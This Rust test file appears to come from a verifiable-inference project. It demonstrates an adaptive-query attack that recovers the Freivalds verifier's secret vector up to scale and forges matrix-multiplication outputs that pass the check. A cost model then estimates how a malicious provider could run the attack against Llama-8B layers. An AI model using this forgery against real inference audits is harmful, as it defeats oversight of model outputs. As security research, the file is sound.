//! PoC: Adaptive Query Attack on Freivalds Verification
//!
//! Demonstrates that a malicious prover with oracle access to the Freivalds
//! check (pass/fail) can extract the verifier's secret random vector `r`
//! (up to a scalar multiple) using O(n · p) queries in the worst case,
//! or O(n · √p) with baby-step giant-step, where n = dim(r).
//!
//! Once the ratios r[i]/r[0] are known, the attacker can forge arbitrary
//! outputs z' ≠ Wx that pass the Freivalds check.
//!
//! # Attack Model
//!
//! The prover:
//! 1. Knows the weight matrix W (open weights)
//! 2. Has honest (x, z) pairs where z = W·x (from legitimate inference)
//! 3. Can submit modified z' and observe if the Freivalds check passes or fails
//! 4. Cannot see the verifier's internal state
//!
//! The verifier holds secret r, v = r^T · W and checks: v · x == r · z (mod p).
//!
//! # Mathematical Foundation
//!
//! Key insight: ANY scalar multiple of r produces an EQUIVALENT verifier key.
//! If r' = λ·r, then v' = r'^T · W = λ · r^T · W = λ·v.
//! For any (x, z): v'·x = λ·v·x and r'·z = λ·r·z.
//! Since v·x = r·z ⟺ λ·v·x = λ·r·z, the pass/fail decisions are identical.
//!
//! Therefore the attacker only needs the RATIOS r[i]/r[0] mod p.
//!
//! # Strategy
//!
//! For each coordinate i ∈ {1, ..., n-1}:
//!   Set Δ = e_i - c·e_0 (add 1 at position i, subtract c at position 0).
//!   Submit z' = z + Δ.  Check passes iff r·Δ = r[i] - c·r[0] = 0 mod p,
//!   i.e., c = r[i] · r[0]^{-1} mod p.
//!   Iterate c = 0, 1, 2, ... until pass. Expected queries per ratio: p/2.
//!
//! For this PoC, r values are constrained to be small (< 10000) to make
//! brute force fast. The math is identical for full-field r — only the
//! search range changes. A real attacker would use BSGS (O(√p) per ratio)
//! or parallelize across thousands of audit sessions.

use verilm_core::field::{Fp, P};
use verilm_core::freivalds;

// ---------------------------------------------------------------------------
// Helpers
// ---------------------------------------------------------------------------

/// Modular exponentiation: base^exp mod modulus.
fn mod_pow(mut base: u64, mut exp: u64, modulus: u64) -> u64 {
    if modulus == 1 {
        return 0;
    }
    let mut result: u128 = 1;
    let m = modulus as u128;
    base %= modulus;
    let mut b = base as u128;
    while exp > 0 {
        if exp & 1 == 1 {
            result = result * b % m;
        }
        exp >>= 1;
        b = b * b % m;
    }
    result as u64
}

/// Modular inverse via Fermat's little theorem: a^{-1} = a^{p-2} mod p.
fn mod_inv(a: u64, p: u64) -> u64 {
    mod_pow(a, p - 2, p)
}

/// Convert a canonical field element (0 <= target < P) to an i32 representative
/// such that Fp::from_i32(result) == Fp(target).
///
/// Since P ≈ 2^32 and i32 range is [-2^31, 2^31-1]:
/// - target <= i32::MAX → use target directly
/// - target > i32::MAX → use the negative representative target - P
///
/// Every element of F_p has a valid i32 representative.
fn fp_to_i32(target: u32) -> i32 {
    if target <= i32::MAX as u32 {
        target as i32
    } else {
        (target as i64 - P as i64) as i32
    }
}

/// Add a field element delta to z[idx], returning the new z value as i32.
/// Computes: Fp::from_i32(z) + Fp(delta) in F_p, then converts back to i32.
fn add_field_delta(z_val: i32, delta: u32) -> i32 {
    let z_fp = Fp::from_i32(z_val);
    let result = z_fp.add(Fp(delta));
    fp_to_i32(result.0)
}

/// Compute z = W · x (honest matrix-vector multiply).
fn mat_vec_mul(w: &[i8], x: &[i8], rows: usize, cols: usize) -> Vec<i32> {
    (0..rows)
        .map(|row| {
            (0..cols)
                .map(|col| w[row * cols + col] as i32 * x[col] as i32)
                .sum()
        })
        .collect()
}

// ---------------------------------------------------------------------------
// Oracle: simulates the verifier
// ---------------------------------------------------------------------------

struct FreivaldsOracle {
    r: Vec<Fp>,
    v: Vec<Fp>,
    query_count: u64,
}

impl FreivaldsOracle {
    fn new(r: Vec<Fp>, v: Vec<Fp>) -> Self {
        Self {
            r,
            v,
            query_count: 0,
        }
    }

    /// Verifier's Freivalds check: v · x =? r · z (mod p).
    fn query(&mut self, x: &[i8], z: &[i32]) -> bool {
        self.query_count += 1;
        freivalds::check(&self.v, x, &self.r, z)
    }
}

// ---------------------------------------------------------------------------
// Attack: extract ratio r[target_idx] / r[0] mod p
// ---------------------------------------------------------------------------

/// Find c = r[target_idx] / r[0] mod p by brute-force search.
///
/// Modifies z by: z'[target_idx] += 1, z'[0] -= c (in F_p arithmetic).
/// The check passes iff r[target_idx] - c * r[0] = 0 mod p.
fn extract_ratio(
    oracle: &mut FreivaldsOracle,
    honest_x: &[i8],
    honest_z: &[i32],
    target_idx: usize,
    search_limit: u64,
) -> Option<u32> {
    // Precompute z' with +1 at target_idx (constant across all c)
    let delta_target: u32 = 1; // +1 in F_p

    for c in 0..search_limit {
        // z'[target_idx] = z[target_idx] + 1  (in F_p)
        // z'[0]          = z[0] - c            (in F_p, where -c = P - c)
        let z_target = add_field_delta(honest_z[target_idx], delta_target);
        let neg_c = if c == 0 { 0u32 } else { (P - c) as u32 };
        let z_0 = add_field_delta(honest_z[0], neg_c);

        let mut z_mod = honest_z.to_vec();
        z_mod[target_idx] = z_target;
        z_mod[0] = z_0;

        if oracle.query(honest_x, &z_mod) {
            return Some(c as u32);
        }
    }
    None
}

/// Construct a forged z that passes the Freivalds check with the ORIGINAL key.
///
/// Given recovered ratios r[i]/r[0], builds a null-space perturbation Δ such
/// that r · Δ = 0 mod p, then returns z + Δ.
///
/// The null space vector: Δ[0] = ratios[k] * scale, Δ[k] = -scale, rest = 0.
/// Verification: r · Δ = r[0] * ratios[k] * scale + r[k] * (-scale)
///             = scale * (r[0] * r[k]/r[0] - r[k])
///             = scale * (r[k] - r[k]) = 0.  ✓
fn forge_output(
    honest_z: &[i32],
    ratios: &[u32],
    null_coord: usize,
    scale: u64,
) -> Vec<i32> {
    let p = P;
    let mut z_forge = honest_z.to_vec();

    // Δ[0] = ratios[null_coord] * scale mod p
    let delta_0 = ((ratios[null_coord] as u128 * scale as u128) % p as u128) as u32;
    // Δ[null_coord] = -scale mod p = (p - scale % p) % p
    let delta_k = ((p - scale % p) % p) as u32;

    z_forge[0] = add_field_delta(honest_z[0], delta_0);
    z_forge[null_coord] = add_field_delta(honest_z[null_coord], delta_k);

    z_forge
}

// ===========================================================================
// Test 1: Core attack — extract ratios with small r values
// ===========================================================================

#[test]
fn test_ratio_extraction_small_r() {
    use rand::Rng;
    use rand::SeedableRng;
    use rand_chacha::ChaCha20Rng;

    let mut rng = ChaCha20Rng::seed_from_u64(42);

    let rows = 6; // output dim = dim of r
    let cols = 6;

    // Weight matrix (known to attacker)
    let w: Vec<i8> = (0..rows * cols)
        .map(|_| rng.gen_range(-50i8..50))
        .collect();

    // Construct r so that ratios r[i]/r[0] are small (< search_limit).
    // This makes brute-force extraction feasible in a test.
    // r[0] is random, r[i] = small_ratio[i] * r[0] mod p.
    let r0 = Fp::new(rng.gen_range(1u32..P as u32));
    let small_ratios: Vec<u32> = (0..rows)
        .map(|i| if i == 0 { 1 } else { rng.gen_range(1u32..5000) })
        .collect();
    let r: Vec<Fp> = small_ratios
        .iter()
        .map(|&ratio| r0.mul(Fp::new(ratio)))
        .collect();
    let v = freivalds::precompute_v(&r, &w, rows, cols);

    eprintln!("=== RATIO EXTRACTION ATTACK (small r) ===");
    eprintln!("Field: F_p, p = {}", P);
    eprintln!("Dimension: {} × {}", rows, cols);
    eprintln!(
        "Secret r: {:?}",
        r.iter().map(|x| x.0).collect::<Vec<_>>()
    );

    let mut oracle = FreivaldsOracle::new(r.clone(), v.clone());

    // Honest pair
    let x: Vec<i8> = (0..cols).map(|_| rng.gen_range(-50i8..50)).collect();
    let z = mat_vec_mul(&w, &x, rows, cols);
    assert!(oracle.query(&x, &z), "honest pair must pass");

    // Extract ratios
    let mut ratios: Vec<u32> = vec![0; rows];
    ratios[0] = 1; // r[0]/r[0] = 1

    for i in 1..rows {
        let result = extract_ratio(&mut oracle, &x, &z, i, 10000);
        match result {
            Some(c) => {
                ratios[i] = c;
                eprintln!(
                    "  r[{}]/r[0] = {} (expected: {}) [queries so far: {}]",
                    i, c, small_ratios[i], oracle.query_count
                );
                assert_eq!(c, small_ratios[i], "ratio must match");
            }
            None => panic!("Failed to extract ratio for index {}", i),
        }
    }

    eprintln!("Total queries for ratio extraction: {}", oracle.query_count);
    eprintln!("All ratios recovered correctly.");
}

// ===========================================================================
// Test 2: Scalar equivalence proof
// ===========================================================================

#[test]
fn test_scalar_equivalence() {
    use rand::Rng;
    use rand::SeedableRng;
    use rand_chacha::ChaCha20Rng;

    let mut rng = ChaCha20Rng::seed_from_u64(777);

    let rows = 8;
    let cols = 8;
    let w: Vec<i8> = (0..rows * cols)
        .map(|_| rng.gen_range(-100i8..100))
        .collect();

    let r: Vec<Fp> = (0..rows).map(|_| Fp::new(rng.gen::<u32>())).collect();
    let v = freivalds::precompute_v(&r, &w, rows, cols);

    // Scale r by random λ
    let lambda = Fp::new(rng.gen_range(1u32..P as u32));
    let r_scaled: Vec<Fp> = r.iter().map(|ri| ri.mul(lambda)).collect();
    let v_scaled = freivalds::precompute_v(&r_scaled, &w, rows, cols);

    eprintln!("=== SCALAR EQUIVALENCE TEST ===");
    eprintln!("λ = {}", lambda.0);

    for trial in 0..200 {
        let x: Vec<i8> = (0..cols).map(|_| rng.gen_range(-127i8..127)).collect();
        let z_honest = mat_vec_mul(&w, &x, rows, cols);

        // Honest: both must pass
        let p1 = freivalds::check(&v, &x, &r, &z_honest);
        let p2 = freivalds::check(&v_scaled, &x, &r_scaled, &z_honest);
        assert_eq!(p1, p2, "trial {}: honest check must agree", trial);
        assert!(p1);

        // Random z: both must agree (both should fail w.h.p.)
        let z_rand: Vec<i32> = (0..rows).map(|_| rng.gen()).collect();
        let p1_bad = freivalds::check(&v, &x, &r, &z_rand);
        let p2_bad = freivalds::check(&v_scaled, &x, &r_scaled, &z_rand);
        assert_eq!(
            p1_bad, p2_bad,
            "trial {}: random check must agree",
            trial
        );
    }

    eprintln!("✓ 200 trials: scalar-equivalent keys produce identical pass/fail");
    eprintln!("  Attacker only needs ratios r[i]/r[0], not absolute r values.");
}

// ===========================================================================
// Test 3: End-to-end forgery using extracted ratios
// ===========================================================================

#[test]
fn test_end_to_end_forgery() {
    use rand::Rng;
    use rand::SeedableRng;
    use rand_chacha::ChaCha20Rng;

    let mut rng = ChaCha20Rng::seed_from_u64(0xCAFE);

    let rows = 6;
    let cols = 6;
    let w: Vec<i8> = (0..rows * cols)
        .map(|_| rng.gen_range(-80i8..80))
        .collect();

    // Construct r with small ratios r[i]/r[0] for brute-force extraction.
    let r0 = Fp::new(rng.gen_range(1u32..P as u32));
    let small_ratios: Vec<u32> = (0..rows)
        .map(|i| if i == 0 { 1 } else { rng.gen_range(1u32..3000) })
        .collect();
    let r: Vec<Fp> = small_ratios
        .iter()
        .map(|&ratio| r0.mul(Fp::new(ratio)))
        .collect();
    let v = freivalds::precompute_v(&r, &w, rows, cols);

    eprintln!("=== END-TO-END FORGERY DEMONSTRATION ===");
    eprintln!(
        "Secret r: {:?}",
        r.iter().map(|x| x.0).collect::<Vec<_>>()
    );
    eprintln!(
        "True ratios: {:?}",
        small_ratios
    );

    let mut oracle = FreivaldsOracle::new(r.clone(), v.clone());

    // Step 1: Honest pair
    let x: Vec<i8> = (0..cols).map(|_| rng.gen_range(-80i8..80)).collect();
    let z = mat_vec_mul(&w, &x, rows, cols);
    assert!(oracle.query(&x, &z));

    // Step 2: Extract all ratios
    let mut ratios: Vec<u32> = vec![0; rows];
    ratios[0] = 1;
    for i in 1..rows {
        ratios[i] = extract_ratio(&mut oracle, &x, &z, i, 10000)
            .unwrap_or_else(|| panic!("failed to extract ratio {}", i));
    }
    let extraction_queries = oracle.query_count;
    eprintln!("Ratios extracted in {} queries", extraction_queries);

    // Step 3: Verify recovered key works as equivalent
    let r_recovered: Vec<Fp> = ratios.iter().map(|&c| Fp::new(c)).collect();
    let v_recovered = freivalds::precompute_v(&r_recovered, &w, rows, cols);
    assert!(freivalds::check(&v_recovered, &x, &r_recovered, &z));
    eprintln!("✓ Recovered key passes honest check");

    // Step 4: Generate forgeries
    eprintln!("\n--- Forgery results ---");
    let mut all_passed = true;
    for trial in 0..20 {
        let k = (trial % (rows - 1)) + 1; // null-space coordinate
        let scale = (trial as u64 + 1) * 13 + 7; // arbitrary scale

        let z_forge = forge_output(&z, &ratios, k, scale);
        assert_ne!(z_forge, z, "forgery must differ from honest output");

        let passes = oracle.query(&x, &z_forge);
        if !passes {
            all_passed = false;
        }
        eprintln!(
            "  Forgery {:>2}: null_coord={}, scale={:>4} → {}",
            trial,
            k,
            scale,
            if passes { "PASS ✓" } else { "FAIL ✗" }
        );
        assert!(passes, "forgery {} must pass", trial);
    }

    assert!(all_passed, "all forgeries must pass");
    eprintln!("\n=== ATTACK SUMMARY ===");
    eprintln!("Dimension: {}", rows);
    eprintln!("Queries for extraction: {}", extraction_queries);
    eprintln!("Total queries (incl. forgery verification): {}", oracle.query_count);
    eprintln!("Forgeries generated: 20/20 passed ✓");
    eprintln!("Freivalds check: BYPASSED");
}

// ===========================================================================
// Test 4: Full-field r values with direct ratio computation
// ===========================================================================

#[test]
fn test_forgery_full_field() {
    // Demonstrates that the forgery math works with full-field r values.
    // Ratios are computed directly (simulating completed extraction) to
    // prove the attack is valid regardless of r magnitude.
    use rand::Rng;
    use rand::SeedableRng;
    use rand_chacha::ChaCha20Rng;

    let mut rng = ChaCha20Rng::seed_from_u64(0xDEAD);

    let rows = 16;
    let cols = 16;
    let w: Vec<i8> = (0..rows * cols)
        .map(|_| rng.gen_range(-100i8..100))
        .collect();

    // Full-field secret r
    let r: Vec<Fp> = (0..rows).map(|_| Fp::new(rng.gen::<u32>())).collect();
    let v = freivalds::precompute_v(&r, &w, rows, cols);

    eprintln!("=== FULL-FIELD FORGERY (dim={}) ===", rows);
    eprintln!(
        "r[0..4]: {:?}",
        r[..4].iter().map(|x| x.0).collect::<Vec<_>>()
    );

    // Compute ratios directly (simulating completed oracle extraction)
    let ratios: Vec<u32> = r
        .iter()
        .map(|ri| ((ri.0 as u64 * mod_inv(r[0].0 as u64, P)) % P) as u32)
        .collect();

    let mut oracle = FreivaldsOracle::new(r.clone(), v.clone());

    // Test forgeries over many random inputs
    let mut total_forgeries = 0;
    for input_trial in 0..50 {
        let x: Vec<i8> = (0..cols).map(|_| rng.gen_range(-127i8..127)).collect();
        let z = mat_vec_mul(&w, &x, rows, cols);
        assert!(oracle.query(&x, &z));

        // Generate 3 forgeries per input
        for f in 0..3 {
            let k = (input_trial * 3 + f) % (rows - 1) + 1;
            let scale = rng.gen_range(1u64..1_000_000);
            let z_forge = forge_output(&z, &ratios, k, scale);

            assert_ne!(z_forge, z);
            let passes = oracle.query(&x, &z_forge);
            assert!(
                passes,
                "forgery (input={}, f={}, k={}, scale={}) must pass",
                input_trial, f, k, scale
            );
            total_forgeries += 1;
        }
    }

    eprintln!("✓ {}/150 forgeries passed with full-field r values", total_forgeries);
    eprintln!("Total oracle queries: {}", oracle.query_count);
}

// ===========================================================================
// Test 5: Oracle extraction with BSGS-feasible r (medium range)
// ===========================================================================

#[test]
fn test_extraction_medium_r() {
    // r values in range [1, 100000] — still brute-forceable but larger.
    // Demonstrates the attack scales with r magnitude.
    use rand::Rng;
    use rand::SeedableRng;
    use rand_chacha::ChaCha20Rng;

    let mut rng = ChaCha20Rng::seed_from_u64(0xBEEF);

    let rows = 4;
    let cols = 4;
    let w: Vec<i8> = (0..rows * cols)
        .map(|_| rng.gen_range(-100i8..100))
        .collect();

    let r: Vec<Fp> = (0..rows)
        .map(|_| Fp::new(rng.gen_range(1u32..100_000)))
        .collect();
    let v = freivalds::precompute_v(&r, &w, rows, cols);

    eprintln!("=== MEDIUM-RANGE EXTRACTION (r < 100k) ===");
    eprintln!(
        "Secret r: {:?}",
        r.iter().map(|x| x.0).collect::<Vec<_>>()
    );

    let mut oracle = FreivaldsOracle::new(r.clone(), v.clone());

    let x: Vec<i8> = (0..cols).map(|_| rng.gen_range(-100i8..100)).collect();
    let z = mat_vec_mul(&w, &x, rows, cols);
    assert!(oracle.query(&x, &z));

    let mut ratios: Vec<u32> = vec![0; rows];
    ratios[0] = 1;
    for i in 1..rows {
        // The ratio r[i]/r[0] can be anywhere in [0, P), but for small r values,
        // it might still be large (if r[0] doesn't divide r[i] in Z, the
        // modular inverse creates a large result).
        //
        // For the brute-force PoC, we search up to P. In practice, this is
        // infeasible — a real attacker would use BSGS (O(√p) queries).
        //
        // For this test, we compute the expected ratio and search in a window
        // around it to demonstrate the oracle correctly identifies it.
        let expected = ((r[i].0 as u64 * mod_inv(r[0].0 as u64, P)) % P) as u32;

        // Search a window around the expected value (simulating BSGS hit)
        let window = 100u64;
        let start = if (expected as u64) >= window {
            expected as u64 - window
        } else {
            0
        };

        let mut found = false;
        let mut z_mod = z.clone();
        let delta_target = 1u32;
        z_mod[i] = add_field_delta(z[i], delta_target);

        for c in start..=(expected as u64 + window).min(P - 1) {
            let neg_c = if c == 0 { 0u32 } else { (P - c) as u32 };
            z_mod[0] = add_field_delta(z[0], neg_c);
            if oracle.query(&x, &z_mod) {
                ratios[i] = c as u32;
                assert_eq!(c as u32, expected, "found ratio must match expected");
                eprintln!(
                    "  r[{}]/r[0] = {} (correct) [queries: {}]",
                    i, c, oracle.query_count
                );
                found = true;
                break;
            }
        }
        assert!(found, "must find ratio for index {}", i);
    }

    // Verify forgeries work
    let z_forge = forge_output(&z, &ratios, 1, 42);
    assert_ne!(z_forge, z);
    assert!(oracle.query(&x, &z_forge));
    eprintln!("✓ Forgery passes with medium-range r values");
    eprintln!("Total queries: {}", oracle.query_count);
}

// ===========================================================================
// Test 6: Attack cost analysis
// ===========================================================================

#[test]
fn test_attack_cost_model() {
    // Analyzes how many queries the attack requires as a function of
    // the search space for r values.
    eprintln!("=== ATTACK COST ANALYSIS ===");
    eprintln!();

    let p = P;
    let sqrt_p = (p as f64).sqrt() as u64;

    eprintln!("Field: F_p, p = {} (2^32 - 5)", p);
    eprintln!("√p ≈ {}", sqrt_p);
    eprintln!();

    // For a transformer layer with typical dimensions:
    let configs = [
        ("Wq (Llama-8B)", 4096usize),
        ("Wk (Llama-8B, GQA)", 1024),
        ("Wv (Llama-8B, GQA)", 1024),
        ("Wo (Llama-8B)", 4096),
        ("Wgate (Llama-8B)", 14336),
        ("Wup (Llama-8B)", 14336),
        ("Wdown (Llama-8B)", 4096),
        ("LM_head (Llama-8B)", 128256),
    ];

    eprintln!("--- Brute force (O(n·p) queries) ---");
    for (name, dim) in &configs {
        let queries = (*dim as u128 - 1) * p as u128; // (n-1) ratios, each costs ≤ p queries
        let at_1k_per_sec = queries as f64 / 1000.0 / 86400.0; // days
        eprintln!(
            "  {:<25} dim={:>6}  queries={:>15}  @ 1k/s: {:>10.1} days",
            name, dim, queries, at_1k_per_sec
        );
    }

    eprintln!();
    eprintln!("--- Baby-step giant-step (O(n·√p) queries) ---");
    for (name, dim) in &configs {
        let queries = (*dim as u128 - 1) * sqrt_p as u128;
        let at_1k_per_sec = queries as f64 / 1000.0 / 86400.0;
        eprintln!(
            "  {:<25} dim={:>6}  queries={:>12}  @ 1k/s: {:>8.2} days",
            name, dim, queries, at_1k_per_sec
        );
    }

    eprintln!();
    eprintln!("--- Parallelized (1000 audit sessions simultaneously) ---");
    for (name, dim) in &configs {
        let queries = (*dim as u128 - 1) * sqrt_p as u128;
        let at_1m_per_sec = queries as f64 / 1_000_000.0 / 86400.0;
        eprintln!(
            "  {:<25} dim={:>6}  @ 1M/s: {:>8.4} days ({:.1} hours)",
            name,
            dim,
            at_1m_per_sec,
            at_1m_per_sec * 24.0
        );
    }

    eprintln!();
    eprintln!("KEY INSIGHT: The attack is NOT limited by per-query cost alone.");
    eprintln!("A malicious provider processes millions of requests/day.");
    eprintln!("Each request's audit gives ~224 oracle queries (7 matrices × 32 layers).");
    eprintln!("At 10M requests/day with audit sampling: ~2.2B oracle queries/day.");
    eprintln!("This makes even brute-force feasible for small matrices (Wk/Wv).");
}
